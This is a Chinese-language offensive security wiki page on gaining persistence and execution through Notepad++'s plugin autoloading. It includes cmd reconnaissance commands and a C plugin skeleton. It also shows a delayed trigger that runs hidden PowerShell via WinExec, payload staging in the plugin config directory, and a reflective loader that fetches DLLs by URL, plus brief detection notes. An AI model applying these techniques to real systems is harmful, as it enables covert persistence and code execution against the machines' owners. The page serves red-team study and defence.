# <span class="translation-source-anchor" id="notepad-plugin-autoload-persistence--execution"></span>Notepad++ 插件自动加载持久化与执行

{{#include ../../banners/hacktricks-training.md}}

Notepad++ 启动时会**自动加载其 `plugins` 子文件夹中的所有插件 DLL**。将恶意插件放入任何**可写的 Notepad++ 安装目录**，即可在编辑器每次启动时于 `notepad++.exe` 进程中执行代码，可用于实现**持久化**、隐蔽的**初始执行**， 或者在以提升权限启动编辑器时，将其用作**进程内加载器**。<sup>[[1]](#references)</sup>

从 **Notepad++ 7.6+** 开始，预期的手动安装布局是**每个插件使用一个子文件夹**（`plugins\<PluginName>\<PluginName>.dll`）。在**便携模式**下（`doLocalConf.xml` 与 `notepad++.exe` 位于同一目录），整个应用程序目录树都保留在该目录中；因此，复制的工具包或管理员工具包通常会变成用户可写的简易代码执行入口。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="writable-plugin-locations"></span>可写的插件位置

- 标准安装：`C:\Program Files\Notepad++\plugins\<PluginName>\<PluginName>.dll`（通常需要管理员权限才能写入）。<sup>[[1]](#references)</sup>
- 低权限操作者可用的可写选项：<sup>[[1]](#references)</sup>
  - 在用户可写的文件夹中使用**便携版 Notepad++**。
  - 将 `C:\Program Files\Notepad++` 复制到用户控制的路径（例如 `%LOCALAPPDATA%\npp\`），然后从该路径运行 `notepad++.exe`。
  - 查找**管理员工具包**、解压后的 ZIP 副本或帮助台工具包；其中可能已包含 `doLocalConf.xml`，且位于 `Program Files` 之外。
- 每个插件都有自己的 `plugins` 子文件夹，并会在启动时自动加载；菜单项显示在**插件**菜单下。<sup>[[2]](#references)</sup>

快速排查：

```cmd
where /r C:\ notepad++.exe 2>nul
for /d %D in ("%ProgramFiles%\Notepad++" "%ProgramFiles(x86)%\Notepad++" "%LOCALAPPDATA%\*notepad*" "%USERPROFILE%\Desktop\*notepad*") do @if exist "%~fD\plugins" echo [*] %~fD
icacls "C:\Program Files\Notepad++\plugins" 2>nul
```

## <span class="translation-source-anchor" id="plugin-load-points-execution-primitives"></span>插件加载点（执行原语）
Notepad++ 需要特定的**导出函数**。这些函数都会在初始化期间调用，提供了多个执行入口：<sup>[[1]](#references)</sup>
- **`DllMain`** — DLL 加载时立即运行（第一个执行点）。
- **`setInfo(NppData)`** — 加载时调用一次，以提供 Notepad++ 句柄；通常在此处注册菜单项。
- **`getName()`** — 返回菜单中显示的插件名称。
- **`getFuncsArray(int *nbF)`** — 返回菜单命令；即使为空，也会在启动期间调用。
- **`beNotified(SCNotification*)`** — 接收 Notepad++ / Scintilla 事件（可用于将有效负载的执行推迟到用户操作或编辑器事件发生时）。
- **`messageProc(UINT, WPARAM, LPARAM)`** — 消息处理函数，适用于较大的数据交换。
- **`isUnicode()`** — 加载时检查的兼容性标志。

大多数导出函数都可以实现为**空桩**；自动加载期间可从 `DllMain` 或上述任一回调中执行代码。

## <span class="translation-source-anchor" id="minimal-malicious-plugin-skeleton"></span>最小恶意插件骨架
编译一个包含预期导出函数的 DLL，并将其放置在可写的 Notepad++ 文件夹下的 `plugins\\MyNewPlugin\\MyNewPlugin.dll` 中：<sup>[[1]](#references)</sup>

```c
BOOL APIENTRY DllMain(HMODULE h, DWORD r, LPVOID) { if (r == DLL_PROCESS_ATTACH) MessageBox(NULL, TEXT("Hello from Notepad++"), TEXT("MyNewPlugin"), MB_OK); return TRUE; }
extern "C" __declspec(dllexport) void setInfo(NppData) {}
extern "C" __declspec(dllexport) const TCHAR *getName() { return TEXT("MyNewPlugin"); }
extern "C" __declspec(dllexport) FuncItem *getFuncsArray(int *nbF) { *nbF = 0; return NULL; }
extern "C" __declspec(dllexport) void beNotified(SCNotification *) {}
extern "C" __declspec(dllexport) LRESULT messageProc(UINT, WPARAM, LPARAM) { return TRUE; }
extern "C" __declspec(dllexport) BOOL isUnicode() { return TRUE; }
```

1. 构建 DLL（使用 Visual Studio/MinGW）。
2. 在 `plugins` 下创建插件子文件夹，并将 DLL 放入其中。
3. 重启 Notepad++；DLL 会自动加载，执行 `DllMain` 及后续回调。

## <span class="translation-source-anchor" id="low-noise-trigger-pattern-via-benotified"></span>通过 `beNotified` 实现低噪声触发模式
出于 OPSEC 考虑，许多载荷**不应**在 `DllMain` 中触发。更隐蔽的做法是让插件正常加载，然后仅在发生真实的编辑器事件后执行，例如**启动完成**、**缓冲区激活**或**首次键入字符**。

```c
static bool fired = false;
extern "C" __declspec(dllexport) void beNotified(SCNotification *n) {
  if (fired) return;
  if (n->nmhdr.code == NPPN_READY ||
      n->nmhdr.code == NPPN_BUFFERACTIVATED ||
      n->nmhdr.code == SCN_CHARADDED) {
    fired = true;
    WinExec("powershell -w hidden -nop -c <payload>", SW_HIDE);
  }
}
```

与嘈杂的 `DllMain` 信标相比，这更符合公开的攻击性研究：DLL 仍会在启动时自动加载，但恶意操作会延迟到 Notepad++ 看起来确实有人在使用时才执行。

## <span class="translation-source-anchor" id="using-the-plugin-config-directory-as-secondary-storage"></span>将插件配置目录用作辅助存储
Notepad++ 提供了 `NPPM_GETPLUGINSCONFIGDIR`，它会返回**当前用户的插件配置目录**。<sup>[[3]](#references)</sup>恶意插件可以利用这一点，让磁盘上的 DLL 保持精简，同时将加密配置、分阶段载荷或任务指令文件存储在一个与正常插件状态相融合的路径中。

```c
wchar_t cfg[MAX_PATH] = {0};
SendMessage(nppData._nppHandle, NPPM_GETPLUGINSCONFIGDIR, MAX_PATH, (LPARAM)cfg);
// Example result: %AppData%\Notepad++\plugins\config
```

在操作上，这适用于以下情况：
- 一个自动加载的微型引导 DLL；
- 无需再次修改主插件二进制文件即可为各用户分发任务指令；
- 将**自动加载触发器**与更庞大的第二阶段分开。

## <span class="translation-source-anchor" id="reflective-loader-plugin-pattern"></span>反射式加载器插件模式
武器化插件可以将 Notepad++ 变成**反射式 DLL 加载器**：<sup>[[1]](#references)</sup>
- 提供一个简洁的 UI/菜单项（例如“LoadDLL”）。
- 接受一个**文件路径**或**URL**以获取载荷 DLL。
- 将 DLL 反射式映射到当前进程中，并调用一个导出入口点（例如获取到的 DLL 内的加载器函数）。
- 优点：复用一个看似无害的 GUI 进程，而不是启动新的加载器；载荷会继承 `notepad++.exe` 的完整性级别（包括提升权限的上下文）。
- 权衡：将**未签名的插件 DLL**写入磁盘会产生明显痕迹；一种实用的变体是仅将自动加载的插件用作存根，并将真正的植入程序加密后暂存于其他位置。

## <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>检测与加固注意事项
- 阻止或监控对 **Notepad++ 插件目录**的写入（包括用户配置文件中的便携版副本）；启用受控文件夹访问或应用程序允许列表。
- 对 `plugins` 下的**新未签名 DLL**、便携版 Notepad++ 目录树的更改，以及来自 `notepad++.exe` 的异常**子进程/网络活动**发出警报。
- 为合法插件建立基线，并调查任何导出常规 Notepad++ 插件接口、同时还会启动 shell、PowerShell 或网络信标的新 DLL。
- 规定只能通过 **插件管理器**安装插件，并限制从不受信任路径运行便携版副本。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [TrustedSec - Notepad++ 插件：插件与有效载荷](https://trustedsec.com/blog/notepad-plugins-plug-and-payload)
- [2] [Notepad++ 用户手册 - 插件](https://npp-user-manual.org/docs/plugins/)
- [3] [Notepad++ 用户手册 - 插件通信](https://npp-user-manual.org/docs/plugin-communication/)

{{#include ../../banners/hacktricks-training.md}}
